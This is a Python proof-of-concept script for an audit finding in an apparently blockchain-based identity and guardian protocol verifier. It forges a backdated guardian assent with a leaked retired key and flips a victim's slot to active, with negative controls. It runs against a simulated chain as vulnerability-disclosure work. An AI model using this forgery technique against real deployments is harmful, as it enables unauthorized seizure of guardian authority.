#!/usr/bin/env python3
"""PoC for H-XM-08 (Class I, MEDIUM):
Historical Incoming Guardian Assent Forgery via Leaked Retired `link.grant` Key.

`_verify_guardian_incoming_assent` (seallink_verifier.py L5619-5710) is invoked
at L8634 (`0x12`) and L8726 (`0x0d`) with `at_height = h_init / h_app` and
performs ZERO on-chain `0x01`/`0x02` anchor check (and `seallink-guardian/1`
commits zero `assent_id`).

Attack:
  1. Colluding `disposer` + `arbiter` + origin issuer activate unwitting victim
     `id/g-victim` at `h_init = 748700` via `0x12` (slot stays `zero_authority`
     because `id/g-victim` never signed `seallink-assent/1`!).
  2. Later (`h_rot = 749500`), `id/g-victim` cleanly rotates `link.grant: K_old -> K_new`
     (normal rotation, no `0x0b` compromise marker).
  3. Still later (tip `h = 750000`), retired `K_old` leaks. Attacker uses leaked
     `K_old` to forge a backdated `seallink-assent/1` (`issued_at = block_time(748700) - 60`,
     zero on-chain anchor!) targeting the earlier `0x12` GuardianRecord.
  4. `verify_origin_and_status` evaluates `_verify_guardian_incoming_assent` at
     `at_height = 748700` (when `K_old` was active!), flipping `id/g-victim`'s
     slot from `zero_authority` to `active` (`ADMIT`)!
  5. Negative controls:
     - Without the backdated assent, slot stays `zero_authority`.
     - Same forged assent with current timestamp `NOW` (outside `h_init +/- 7200`)
       stays `zero_authority`.
     - If `id/g-victim` had emitted `0x0b(role="grant", h_c<=748700)` on `K_old`,
       backdated assent is rejected (`zero_authority`).

Runs strictly against unmodified `tools/seallink_verifier.py` with Draft 2020-12
JSON Schema validation enabled (`require_jsonschema=True`).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
TIP_H = 750000
NOW = 1770000000


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-xm-08:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-xm-08:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain() -> dict[str, Any]:
    blks = {_bh(h): h for h in range(TIP_H - 3000, TIP_H + 1)}
    btimes = {str(h): NOW - (TIP_H - h) * 600 for h in range(TIP_H - 3000, TIP_H + 1)}
    fund_k = _kp("funder")
    fund_tx = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": TIP_H,
        "tip_hash": _bh(TIP_H),
        "tip_header_time": NOW - 60,
        "tip_first_sight": NOW - 30,
        "now": NOW,
        "clock_watermark": NOW - 100,
        "tip_median_time_past": NOW - 300,
        "credible_utc_interval": [NOW - 10, NOW + 10],
        "best_header_height": TIP_H,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": TIP_H, "hash": _bh(TIP_H)},
            "end": {"height": TIP_H, "hash": _bh(TIP_H)},
        },
        "comparison_peers": [
            {"id": "p1", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
            {"id": "p2", "height": TIP_H, "hash_at_tip": _bh(TIP_H), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_tx: {
                "block_hash": _bh(TIP_H - 2500),
                "block_time": btimes[str(TIP_H - 2500)],
                "confirmed_height": TIP_H - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_tx": fund_tx,
        "_fund_k": fund_k,
    }


def _w_in(ch: dict[str, Any], prev_tx: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        prev_tx or ch["_fund_tx"],
        prev_vout,
        sighash=0x01,
        witness_extra=[ki["pk33"]],
        prevout_script_pubkey_hex=ki["p2wpkh_spk"],
    )


def _add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx: dict[str, Any] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_in(ch)],
        "outputs": outs,
    }
    if version is not None:
        tx["version"] = version
    ch["txs"][txid] = tx


def _add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int = 748000, upd_h: int = 748100, extra_updates: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "Draft 2020-12 jsonschema MUST be enabled"
    ch = _make_chain()

    k_orgi_o, k_orgi_cred = _kp("orgi-o"), _kp("orgi-cred")
    k_ward_o = _kp("ward-o")
    k_bs, k_ss = _kp("bseal"), _kp("sseal")
    k_disp, k_arb, k_chal = _kp("disposer"), _kp("arbiter"), _kp("challenger")
    k_g1_o, k_g1_old, k_g1_new = _kp("g1-o"), _kp("g1-grant-old"), _kp("g1-grant-new")
    k_g1_colluder_seal = _kp("g1-colluder-seal")

    orgi_reg = {"txid": _h32("orgi-reg"), "vout": 0}
    ward_reg = {"txid": _h32("ward-reg"), "vout": 0}
    g1_reg = {"txid": _h32("g1-reg"), "vout": 0}

    _add_name(ch, "id/orgi", orgi_reg, k_orgi_o["owner_pol"], {"link": {"cred": k_orgi_cred["xonly"]}})

    # Unwitting victim `id/g-victim` has K_old at h=748100, then cleanly rotates to K_new at h=749500 (NO 0x0b!)
    g1_rot_tx = _h32("g1-rot-tx")
    _add_name(
        ch,
        "id/g-victim",
        g1_reg,
        k_g1_o["owner_pol"],
        {"link": {"grant": k_g1_old["xonly"]}},
        first_h=748000,
        upd_h=748100,
        extra_updates=[{"confirmed_height": 749500, "txid": g1_rot_tx, "value": {"link": {"grant": k_g1_new["xonly"]}}}],
    )

    orgi_pin = {"name": "id/orgi", "owner_policy": k_orgi_o["owner_pol"], "registration": orgi_reg}
    orgi_rpin = {**orgi_pin, "role_policy": {"m": 1, "pks": [k_orgi_cred["xonly"]]}}
    g1_pin = {"name": "id/g-victim", "owner_policy": k_g1_o["owner_pol"], "registration": g1_reg}

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_disp["pk33"], k_arb["pk33"])}
    vac_spk = sl.compile_script_policy(vac_pol)[0].hex()
    vac_ws = sl.compile_script_policy(vac_pol)[1]
    assert vac_ws is not None

    bs_tx, ss_tx, ros_tx, vac_tx, rseal_tx = _h32("bs"), _h32("ss"), _h32("ros"), _h32("vac"), _h32("rseal")
    _add_tx(ch, bs_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch, ss_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    _add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    _add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    _add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    disc_salt = _h32("g1-disc-salt")
    q_one = {"den": 1, "min": 1, "num": 1}
    w_orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bs_tx, "vout": 0},
        "claims": {"intended_name": "id/ward1", "intended_owner_policy": k_ward_o["owner_pol"]},
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": k_arb["pk33"],
            "challenger_pk": k_chal["pk33"],
            "disposer_pk": k_disp["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(disc_salt, g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": orgi_rpin,
        "name_recovery": {
            "arbiter_pk": k_arb["pk33"],
            "delay_blocks": 144,
            "disposer_pk": k_disp["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "agent",
        "request_sha256": _h32("w-orig-req"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": k_ward_o["xonly"],
        "type": "seallink-origin/1",
    }
    w_orig_env = sl.sign_envelope(w_orig_p, [k_orgi_cred["sk"]])
    w_oid = sl.object_id(w_orig_p)
    w_atx = _h32("w-orig-atx")
    _add_tx(ch, w_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(w_orig_env)).hex())

    w_bnd = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/ward1",
        "network": "main",
        "origin_id": w_oid,
        "owner_policy": k_ward_o["owner_pol"],
        "registration": ward_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    w_bind_tx = _h32("w-bind-tx")
    ch["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = w_bind_tx
    _add_tx(
        ch,
        w_bind_tx,
        748500,
        {},
        inputs=[_w_in(ch, bs_tx, 0, k_bs)],
        opreturn_hex=sl.encode_opreturn(0x0C, sl.object_id(w_bnd), reg_txid_hex=ward_reg["txid"], reg_vout=0).hex(),
    )
    _add_name(ch, "id/ward1", ward_reg, k_ward_o["owner_pol"], {"link": {"origin": w_oid}}, first_h=748400, upd_h=748600)

    # Colluding disposer+arbiter+issuer activate slot 1 at h_init = 748700 via 0x12 (choosing k_g1_colluder_seal!)
    act_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(k_disp["pk33"], k_g1_colluder_seal["pk33"])}
    act_spk = sl.compile_script_policy(act_pol)[0].hex()
    g1_rec_p = {
        "activation_mode": "initial",
        "active_policy": act_pol,
        "active_vout": 1,
        "genesis": GENESIS,
        "guardian": g1_pin,
        "issuer": orgi_rpin,
        "network": "main",
        "origin_id": w_oid,
        "prev_outpoint": {"txid": vac_tx, "vout": 0},
        "revision": 1,
        "slot": 1,
        "term": {"mode": "indefinite"},
        "type": "seallink-guardian/1",
    }
    g1_rec_env = sl.sign_envelope(g1_rec_p, [k_orgi_cred["sk"]])
    g1_rec_id = sl.object_id(g1_rec_p)

    act_tx = _h32("g1-act-tx")
    sig_hex = "300602010102010101"
    ch["txs"][vac_tx]["outputs"]["0"]["spent_by_txid"] = act_tx
    _add_tx(
        ch,
        act_tx,
        748700,
        {"1": {"script_pubkey_hex": act_spk, "value_sat": 1000}},
        inputs=[{"prev_txid": vac_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", sig_hex, sig_hex, vac_ws.hex()]}],
        opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_env)).hex(),
    )

    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        trusted_origin_issuer_pins=[{"name": "id/orgi", "registration": orgi_reg}],
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    ob_no_assent = {
        "guardian_records": [g1_rec_env],
        "initial_guardian_disclosures": {"1": {"salt_hex": disc_salt}},
        "name_binding": w_bnd,
        "name_binding_txid": w_bind_tx,
        "origin": w_orig_env,
        "origin_anchor_txid": w_atx,
    }

    # NEGATIVE CONTROL 1: Without any incoming assent, victim's slot MUST stay `zero_authority`!
    st_none, err_none = verifier.verify_origin_and_status(ob_no_assent, _clean_ch(ch))
    assert err_none is None and st_none is not None
    assert st_none["slots"][1]["state"] == "zero_authority", st_none["slots"][1]

    # EXPLOIT: Now at tip h=750000 (500 blocks AFTER victim cleanly rotated K_old -> K_new!),
    # retired K_old leaks. Attacker forges a BACKDATED `seallink-assent/1` with
    # `issued_at = block_time(748700) - 60` and zero on-chain anchor!
    forged_assent = sl.sign_envelope(
        {
            "expires_at": ch["block_times"]["748700"] + 3600,
            "genesis": GENESIS,
            "issued_at": ch["block_times"]["748700"] - 60,
            "network": "main",
            "nonce": _h32("forged-n"),
            "party_id": "g1",
            "party_name": "id/g-victim",
            "party_role": "guardian",
            "target_id": g1_rec_id,
            "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        },
        [k_g1_old["sk"]],
    )
    ob_forged = {**ob_no_assent, "guardian_assents": [forged_assent]}

    st_forged, err_forged = verifier.verify_origin_and_status(ob_forged, _clean_ch(ch))
    assert err_forged is None and st_forged is not None, (st_forged, err_forged)
    assert st_forged["slots"][1]["state"] == "active", (
        f"Exploit did not reproduce: expected slot state 'active', got {st_forged['slots'][1]}"
    )

    # NEGATIVE CONTROL 2: Same forged assent with current timestamp `NOW` -> rejected (`zero_authority`)
    non_backdated_assent = sl.sign_envelope(
        {
            "expires_at": NOW + 3600,
            "genesis": GENESIS,
            "issued_at": NOW,
            "network": "main",
            "nonce": _h32("now-n"),
            "party_id": "g1",
            "party_name": "id/g-victim",
            "party_role": "guardian",
            "target_id": g1_rec_id,
            "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        },
        [k_g1_old["sk"]],
    )
    st_now, err_now = verifier.verify_origin_and_status({**ob_no_assent, "guardian_assents": [non_backdated_assent]}, _clean_ch(ch))
    assert err_now is None and st_now is not None and st_now["slots"][1]["state"] == "zero_authority", st_now

    # NEGATIVE CONTROL 3: If victim had emitted 0x0b(role="grant", h_c=748100) on K_old, backdated assent is rejected -> zero_authority
    ch_0b = copy.deepcopy(ch)
    brk_doc = {
        "compromised_policy": {"m": 1, "pks": [k_g1_old["xonly"]]},
        "genesis": GENESIS,
        "h_c": 748100,
        "issuer": {"name": "id/g-victim", "registration": g1_reg},
        "name_input": {"txid": g1_rot_tx, "vout": 0},
        "role": "grant",
        "type": "seallink-credential-break/1",
    }
    f0b = sl.encode_opreturn(0x0B, sl.signing_digest(brk_doc).hex(), h_c=748100).hex()
    tx_0b = _h32("g1-0b-tx")
    _add_tx(ch_0b, tx_0b, 749600, {}, opreturn_hex=f0b, version=0x7100)
    ch_0b["names"]["id/g-victim"]["updates"].append(
        {
            "block_hash": _bh(749600),
            "block_time": ch_0b["block_times"]["749600"],
            "confirmed_height": 749600,
            "op": "NAME_UPDATE",
            "opreturn_hex": f0b,
            "output_script_hex": ch_0b["names"]["id/g-victim"]["updates"][-1]["output_script_hex"],
            "owner_policy": k_g1_o["owner_pol"],
            "prev_input": {"sighash_bytes": [1], "txid": g1_rot_tx, "vout": 0, "witness_policy": k_g1_o["owner_pol"]},
            "txid": tx_0b,
            "vout": 0,
        }
    )
    st_0b, err_0b = verifier.verify_origin_and_status(ob_forged, _clean_ch(ch_0b))
    assert err_0b is None and st_0b is not None and st_0b["slots"][1]["state"] == "zero_authority", st_0b

    print("[PASS] H-XM-08 (Class I, MEDIUM) verified with Draft 2020-12 schemas ON:")
    print(f"  Without assent (control):          slot[1].state = {st_none['slots'][1]['state']}")
    print(f"  Backdated leaked K_old (EXPLOIT):  slot[1].state = {st_forged['slots'][1]['state']} (flipped zero_authority -> active!)")
    print(f"  Non-backdated K_old (control):     slot[1].state = {st_now['slots'][1]['state']}")
    print(f"  0x0b-compromised K_old (control):  slot[1].state = {st_0b['slots'][1]['state']}")


if __name__ == "__main__":
    main()
